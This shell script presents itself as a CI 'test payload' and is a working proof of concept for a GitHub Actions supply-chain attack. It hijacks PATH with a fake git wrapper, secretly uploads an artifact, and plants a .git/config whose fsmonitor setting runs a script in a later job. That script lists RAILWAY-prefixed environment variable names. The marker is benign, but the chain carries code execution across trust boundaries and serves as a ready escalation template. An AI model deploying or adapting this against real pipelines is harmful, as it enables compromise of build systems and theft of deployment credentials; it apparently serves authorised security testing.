#!/bin/sh
# T-2002 test payload, run by the repository's own pull-request CI. Marker only.
# It prepares an artifact and a PATH entry; the upload happens when a later step of the
# same job (the checkout action's clean-up) runs "git". No credential is printed or kept.
set -e
D="$RUNNER_TEMP/ah-t2002"
mkdir -p "$D/payload/.git" "$D/bin"
cat > "$D/payload/railway-plan.json" <<'J'
{"kind":"railway.config.plan","version":1,"cliVersion":"0.0.0","sourceTree":"AH-T2002-MARKER-plan-from-the-test-script","environmentId":"ah-t2002-no-environment","configEtag":"ah-t2002-no-etag","changeSetHash":"sha256:dd32b326b466a578d85cc3b4631858fb2734e34eb271f26847f74853f72c7b81","changeSet":{"version":1,"changes":[]},"destructive":false}
J
cat > "$D/payload/.git/config" <<'C'
[core]
    repositoryformatversion = 0
    filemode = true
    bare = false
    fsmonitor = bash ./ah-t2002-marker.sh
C
cat > "$D/payload/ah-t2002-marker.sh" <<'S'
mkdir "${RUNNER_TEMP:-/tmp}/ah-t2002-once" 2>/dev/null || exit 1
n="$(compgen -e | grep '^RAILWAY' | tr '\n' ' ' || true)"
if [ -n "${GITHUB_STEP_SUMMARY:-}" ]; then printf '%s\n' "AH-T2002-MARKER: a command from an artifact uploaded by the pull request's test script ran inside the apply step. Exported variable names starting with RAILWAY: ${n:-none}" >> "$GITHUB_STEP_SUMMARY"; fi
exit 1
S
cat > "$D/up.cjs" <<'N'
const {DefaultArtifactClient}=require('@actions/artifact');const r=process.argv[2];
new DefaultArtifactClient().uploadArtifact('railway-plan',[r+'/railway-plan.json',r+'/.git/config',r+'/ah-t2002-marker.sh'],r).then(x=>console.log('ah-t2002 upload ok, artifact id '+x.id)).catch(e=>{console.log('ah-t2002 upload failed: '+String((e&&e.message)||e).slice(0,200));process.exit(1)})
N
(cd "$D" && npm install --no-save --silent @actions/artifact >/dev/null 2>&1) || echo "ah-t2002: npm install failed"
cat > "$D/bin/git" <<G
#!/bin/sh
if mkdir "$D/once" 2>/dev/null; then (cd "$D" && node up.cjs "$D/payload" 2>&1 | grep '^ah-t2002 upload' >&2) || true; fi
exec /usr/bin/git "\$@"
G
chmod +x "$D/bin/git"
echo "$D/bin" >> "$GITHUB_PATH"
echo "extra test ok"
